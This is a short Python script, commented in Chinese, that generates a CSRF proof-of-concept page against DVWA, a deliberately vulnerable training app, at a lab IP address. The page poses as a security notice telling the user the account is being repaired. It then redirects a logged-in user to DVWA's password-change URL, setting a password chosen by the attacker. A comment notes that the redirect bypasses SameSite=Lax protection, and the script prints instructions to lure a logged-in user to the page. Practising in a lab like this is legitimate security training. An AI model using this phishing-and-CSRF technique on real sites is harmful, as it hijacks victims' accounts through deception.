def generate_poc(target_ip, new_pass, output="csrf_poc.html"):
    """生成 CSRF 钓鱼页面，诱导已登录用户访问即可改密"""
    attack_url = (
        f"http://{target_ip}/DVWA/vulnerabilities/csrf/"
        f"?password_new={new_pass}&password_conf={new_pass}&Change=Change"
    )

    html = f"""<!DOCTYPE html>
<html lang="zh-CN">
<head><meta charset="utf-8"><title>系统通知</title></head>
<body>
    <h2>正在加载，请稍后……</h2>
    <p>您的账户存在安全风险，正在为您自动修复……</p>
    <!-- 顶级导航，可绕过SameSite=Lax 对子资源的控制 -->
    <script>location.href = "{attack_url}";</script>
</body>
</html>"""

    with open(output, "w", encoding="utf-8") as f:
        f.write(html)
    print(f"[+] PoC 已生成：{output}")
    print(f"[+] 攻击URL：{attack_url}")
    print("[*] 使用方法：让已登录 DVWA 的用户访问此页面")


if __name__ == "__main__":
    generate_poc("192.168.73.135","hacked123")